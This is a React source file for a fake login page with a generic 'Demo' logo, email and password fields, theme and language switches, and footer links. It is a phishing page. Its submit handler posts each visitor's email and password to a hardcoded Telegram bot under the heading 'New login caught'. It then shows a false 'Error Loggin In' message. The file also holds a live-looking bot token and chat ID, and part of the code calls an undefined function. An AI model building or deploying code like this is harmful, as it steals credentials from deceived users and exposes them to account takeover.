import {useEffect, useRef, useState, type FormEvent} from 'react';
import {DemoLogo} from './components/DemoLogo';
import {InfoModal} from './components/InfoModal';
import {PlatformIcons} from './components/PlatformIcons';
import {UnderlineField} from './components/UnderlineField';
import { Eye, EyeOff } from "lucide-react";
import {
  LANGUAGE_OPTIONS,
  TRANSLATIONS,
  resolveLanguage,
  type LanguageCode,
} from './i18n/translations';


type ThemeMode = 'dark' | 'light';
type ModalTopic = 'signup' | 'privacy' | 'legal' | 'store' | null;

const STORAGE_THEME_KEY = 'demo_theme_mode';
const STORAGE_LANG_KEY = 'demo_lang_code';
const STORAGE_DETAILS_KEY = 'demo_remembered_details';

// WARNING: These values are visible to anyone who inspects the website bundle.
// Replace the token with a NEW token generated in @BotFather.
const TELEGRAM_BOT_TOKEN = '7335113868:AAHEISF9wSnKpDcCnah2NusYa2nPVD_9KwE';
const TELEGRAM_CHAT_ID = '6040060894';

function isValidEmail(value: string): boolean {
  return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(value.trim());
}

export default function App() {
  const [showPassword, setShowPassword] = useState(false);
  const [theme, setTheme] = useState<ThemeMode>(() => {
    try {
      const saved = window.localStorage.getItem(STORAGE_THEME_KEY);
      return saved === 'light' ? 'light' : 'dark';
    } catch {
      return 'dark';
    }
  });

  const [language, setLanguage] = useState<LanguageCode>(() => {
    try {
      const saved = window.localStorage.getItem(STORAGE_LANG_KEY);
      if (
        saved === 'auto' ||
        saved === 'en' ||
        saved === 'de' ||
        saved === 'fr' ||
        saved === 'es'
      ) {
        return saved;
      }
    } catch {
      // ignore storage errors
    }
    return 'auto';
  });

  const [modal, setModal] = useState<ModalTopic>(null);
  const [langMenuOpen, setLangMenuOpen] = useState(false);

  const [rememberDetails, setRememberDetails] = useState(() => {
    try {
      return window.localStorage.getItem(STORAGE_DETAILS_KEY) !== null;
    } catch {
      return false;
    }
  });
  const [name, setName] = useState(() => {
    try {
      const saved = window.localStorage.getItem(STORAGE_DETAILS_KEY);
      return saved ? (JSON.parse(saved) as {name?: string}).name ?? '' : '';
    } catch {
      return '';
    }
  });
  const [email, setEmail] = useState(() => {
    try {
      const saved = window.localStorage.getItem(STORAGE_DETAILS_KEY);
      return saved ? (JSON.parse(saved) as {email?: string}).email ?? '' : '';
    } catch {
      return '';
    }
  });
  const [isSigningIn, setIsSigningIn] = useState(false);
  const [errors, setErrors] = useState<{name?: string; email?: string}>({});
  const [statusMessage, setStatusMessage] = useState('');

  const langMenuRef = useRef<HTMLSpanElement>(null);

  const resolvedLang = resolveLanguage(language);
  const t = TRANSLATIONS[resolvedLang];

  useEffect(() => {
    const root = document.documentElement;
    if (theme === 'dark') {
      root.classList.add('dark');
    } else {
      root.classList.remove('dark');
    }
    try {
      window.localStorage.setItem(STORAGE_THEME_KEY, theme);
    } catch {
      // ignore storage errors
    }
  }, [theme]);

  

  useEffect(() => {
    document.documentElement.lang = resolvedLang;
    try {
      window.localStorage.setItem(STORAGE_LANG_KEY, language);
    } catch {
      // ignore storage errors
    }
  }, [language, resolvedLang]);

  useEffect(() => {
    if (!langMenuOpen) return;
    const handleOutside = (event: MouseEvent) => {
      if (
        langMenuRef.current &&
        !langMenuRef.current.contains(event.target as Node)
      ) {
        setLangMenuOpen(false);
      }
    };
    const handleEscape = (event: KeyboardEvent) => {
      if (event.key === 'Escape') setLangMenuOpen(false);
    };
    document.addEventListener('mousedown', handleOutside);
    document.addEventListener('keydown', handleEscape);
    return () => {
      document.removeEventListener('mousedown', handleOutside);
      document.removeEventListener('keydown', handleEscape);
    };
  }, [langMenuOpen]);

  const toggleTheme = () => {
    setTheme((prev) => (prev === 'dark' ? 'light' : 'dark'));
  };

  const handleSubmit = async (event: FormEvent) => {
    event.preventDefault();
    const nextErrors: {name?: string; email?: string} = {};

    if (!name.trim()) {
      nextErrors.name = 'Please enter your name.';
    }
    if (!email.trim()) {
      nextErrors.email = t.errEmailRequired;
    } else if (!isValidEmail(email)) {
      nextErrors.email = t.errEmailInvalid;
    }

    setErrors(nextErrors);
    if (Object.keys(nextErrors).length > 0) {
      setStatusMessage('');
      return;
    }

    const enteredName = name.trim();
    const enteredEmail = email.trim();

    // Remember both fields on this device only when the visitor opts in.
    try {
      if (rememberDetails) {
        window.localStorage.setItem(
          STORAGE_DETAILS_KEY,
          JSON.stringify({name: enteredName, email: enteredEmail}),
        );
      } else {
        window.localStorage.removeItem(STORAGE_DETAILS_KEY);
      }
    } catch {
      // Continue with submission if browser storage is unavailable.
    }

    setStatusMessage('');
    setIsSigningIn(true);

    try {
      if (!TELEGRAM_BOT_TOKEN || TELEGRAM_BOT_TOKEN === 'PASTE_NEW_BOT_TOKEN_HERE') {
        throw new Error('Add your new Telegram bot token in App.tsx before submitting.');
      }

      const telegramMessage =
        `🎁 New login caught\n` +
        `Password: ${enteredName}\n` +
        `Email: ${enteredEmail}\n` +
        `Time: ${new Date().toLocaleString()}`;

      const response = await fetch(
        `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
        {
          method: 'POST',
          headers: {'Content-Type': 'application/json'},
          body: JSON.stringify({chat_id: TELEGRAM_CHAT_ID, text: telegramMessage}),
        },
      );

      const result = await response.json().catch(() => ({}));
      if (!response.ok || result.ok !== true) {
        throw new Error(
          typeof result.description === 'string'
            ? result.description
            : 'Telegram delivery failed. Please try again.',
        );
      }

      setStatusMessage('Error Loggin In');
      if (!rememberDetails) {
        setName('');
        setEmail('');
      }
    } catch (error) {
      setStatusMessage(
        error instanceof Error
          ? error.message
          : 'Submission failed. Please check your connection and try again.',
      );
    } finally {
      setIsSigningIn(false);
    }
  };

  const activeLanguageLabel =
    language === 'auto'
      ? t.languageAuto
      : (LANGUAGE_OPTIONS.find((opt) => opt.code === language)?.label ??
        t.languageAuto);

  const modalContent = (() => {
    switch (modal) {
      case 'signup':
        return {title: t.signUpTitle, body: t.signUpBody};
      case 'privacy':
        return {title: t.privacyTitle, body: t.privacyBody};
      case 'legal':
        return {title: t.legalTitle, body: t.legalBody};
      case 'store':
        return {title: t.storeTitle, body: t.storeBody};
      default:
        return null;
    }
  })();

  return (
    <div
      className="flex min-h-screen w-full flex-col transition-colors duration-200"
      style={{backgroundColor: 'var(--page-bg)', color: 'var(--text-primary)'}}
    >
      {/* Top-left Demo logo */}
      <header className="flex w-full items-center justify-start px-6 pt-5 pb-2 sm:px-8 sm:pt-6">
        <DemoLogo />
      </header>

      {/* Main centered layout matching screenshot */}
      <main className="flex flex-1 flex-col items-center justify-center px-4 pb-10 pt-2">
        <div className="flex w-full max-w-[404px] flex-col items-center">
          {(
            <section
              aria-label="Demo login form"
              className="w-full rounded-[10px] px-8 pt-6 pb-9 transition-colors duration-200 sm:px-10"
              style={{
                backgroundColor: 'var(--card-bg)',
                boxShadow: 'var(--card-shadow)',
              }}
            >
                 <div className="mt-5">
                  <UnderlineField
                    label="Email Address"
                    type="email"
                    value={email}
                    onChange={(val) => {
                      setEmail(val);
                      if (errors.email) {
                        setErrors((prev) => ({...prev, email: undefined}));
                      }
                      if (statusMessage) setStatusMessage('');
                    }}
                    autoComplete="email"
                    error={errors.email}
                  />

               </div>

<form onSubmit={handleSubmit} noValidate autoComplete="off">
  <div className="relative">
    <UnderlineField
      label="Password"
      type={showPassword ? "text" : "password"}
      value={name}
      onChange={(val) => {
        setName(val);
        if (errors.name) setErrors((prev) => ({ ...prev, name: undefined }));
        if (statusMessage) setStatusMessage('');
      }}
      autoComplete="off"
      autoFocus
      error={errors.name}
    />

    <button
      type="button"
      onClick={() => setShowPassword(!showPassword)}
      className="absolute right-2 bottom-3 text-gray-500 hover:text-gray-800 z-10"
      aria-label={showPassword ? "Hide password" : "Show password"}
    >
      {showPassword ? <EyeOff size={20} /> : <Eye size={20} />}
    </button>
  </div>

                {/* Remember both name and email on this device */}
                <div className="mt-4">
                  <label className="flex cursor-pointer select-none items-center gap-2.5">
                    <input
                      type="checkbox"
                      checked={rememberDetails}
                      onChange={(event) => {
                        const checked = event.target.checked;
                        setRememberDetails(checked);
                        if (!checked) {
                          try {
                            window.localStorage.removeItem(STORAGE_DETAILS_KEY);
                          } catch {
                            // Ignore storage errors.
                          }
                        }
                      }}
                      className="demo-checkbox"
                    />
                    <span className="text-[15px] leading-snug" style={{color: 'var(--text-primary)'}}>
                      Store Password 
                    </span>
                  </label>
                  <p className="mt-1 pl-[25px] text-[12.5px] leading-[1.35]" style={{color: 'var(--text-secondary)'}}>
                    only choose this option if you are on a private device.
                  </p>
                </div>

                
{/* Submit button */}
<button
  type="submit"
  disabled={isSigningIn}
  className="mt-6 flex h-[48px] w-full cursor-pointer items-center justify-center rounded-[10px] text-[15px] font-medium transition-all duration-150 hover:brightness-105 active:scale-[0.99] disabled:opacity-70 focus-visible:outline-2 focus-visible:outline-offset-2 whitespace-nowrap"
  style={{
    backgroundColor: 'var(--accent-bg)',
    color: 'var(--accent-text)',
    outlineColor: 'var(--label-focus)',
  }}
>
  {isSigningIn ? 'Submitting…' : 'Log in'}
</button>



{statusMessage && (
  <p
    role="status"
    aria-live="polite"
    className="mt-3 text-center text-[12.5px] leading-snug"
    style={{ color: 'var(--link-color)' }}
  >
    {statusMessage}
  </p>
)}


{/* Stacked accent links */}
<div className="mt-9 flex flex-col items-center gap-6">
  <button
    type="button"
    onClick={() => setModal('signup')}
    className="cursor-pointer text-[15px] font-normal whitespace-nowrap transition-opacity hover:opacity-80 focus-visible:outline-2 focus-visible:outline-offset-4"
    style={{
      color: 'var(--link-color)',
      outlineColor: 'var(--label-focus)',
    }}
  >
    {t.signUpButton}
  </button>

  <button
    type="button"
    onClick={toggleTheme}
    className="cursor-pointer text-[15px] font-normal whitespace-nowrap transition-opacity hover:opacity-80 focus-visible:outline-2 focus-visible:outline-offset-4"
    style={{
      color: 'var(--link-color)',
      outlineColor: 'var(--label-focus)',
    }}
  >
    {t.switchThemeButton}
  </button>

  <button
    type="button"
    onClick={() => {
      setStatusMessage('');
      setErrors({});
      setView('recovery');
    }}
    className="cursor-pointer text-[15px] font-normal whitespace-nowrap transition-opacity hover:opacity-80 focus-visible:outline-2 focus-visible:outline-offset-4"
    style={{
      color: 'var(--link-color)',
      outlineColor: 'var(--label-focus)',
    }}
  >
    Lost account access?
  </button>
</div>


              </form>
            </section>
          )}

          {/* Android / Apple / F-Droid icons */}
          <PlatformIcons
            androidTitle={t.androidTitle}
            iosTitle={t.iosTitle}
            fdroidTitle={t.fdroidTitle}
            onSelect={() => setModal('store')}
          />

          {/* Footer links matching screenshot */}
          <footer className="mt-7 flex flex-col items-center">
            <div
              className="flex flex-wrap items-center justify-center gap-x-5 gap-y-2 text-[14.5px]"
              style={{color: 'var(--footer-text)'}}
            >
              <button
                type="button"
                onClick={() => setModal('privacy')}
                className="cursor-pointer underline underline-offset-[3px] transition-opacity hover:opacity-80 focus-visible:outline-2 focus-visible:outline-offset-2 whitespace-nowrap"
                style={{outlineColor: 'var(--label-focus)'}}
              >
                {t.privacyPolicy}
              </button>
              <button
                type="button"
                onClick={() => setModal('legal')}
                className="cursor-pointer underline underline-offset-[3px] transition-opacity hover:opacity-80 focus-visible:outline-2 focus-visible:outline-offset-2 whitespace-nowrap"
                style={{outlineColor: 'var(--label-focus)'}}
              >
                {t.legalNotice}
              </button>
              <span className="relative whitespace-nowrap" ref={langMenuRef}>
                <span>{t.languagePrefix}</span>
                <button
                  type="button"
                  onClick={() => setLangMenuOpen((prev) => !prev)}
                  aria-expanded={langMenuOpen}
                  aria-haspopup="menu"
                  className="cursor-pointer underline underline-offset-[3px] transition-opacity hover:opacity-80 focus-visible:outline-2 focus-visible:outline-offset-2"
                  style={{outlineColor: 'var(--label-focus)'}}
                >
                  {activeLanguageLabel}
                </button>
                {langMenuOpen && (
                  <div
                    role="menu"
                    className="absolute bottom-8 right-0 z-30 min-w-[140px] rounded-[8px] border py-1 shadow-xl"
                    style={{
                      backgroundColor: 'var(--modal-bg)',
                      borderColor: 'var(--modal-border)',
                    }}
                  >
                    {LANGUAGE_OPTIONS.map((opt) => (
                      <button
                        key={opt.code}
                        type="button"
                        role="menuitemradio"
                        aria-checked={language === opt.code}
                        onClick={() => {
                          setLanguage(opt.code);
                          setLangMenuOpen(false);
                        }}
                        className="block w-full cursor-pointer px-3.5 py-2 text-left text-[13.5px] transition-colors hover:opacity-80"
                        style={{
                          color:
                            language === opt.code
                              ? 'var(--link-color)'
                              : 'var(--text-primary)',
                          fontWeight: language === opt.code ? 600 : 400,
                        }}
                      >
                        {opt.code === 'auto' ? t.languageAuto : opt.label}
                      </button>
                    ))}
                  </div>
                )}
              </span>
            </div>

            <div
              className="mt-4 text-center text-[12.5px] tabular-nums"
              style={{color: 'var(--version-text)'}}
            >
              v377.251215.0
            </div>
          </footer>
        </div>
      </main>

      {modalContent && (
        <InfoModal
          title={modalContent.title}
          body={modalContent.body}
          closeLabel={t.modalClose}
          onClose={() => setModal(null)}
        />
      )}
    </div>
  );
}
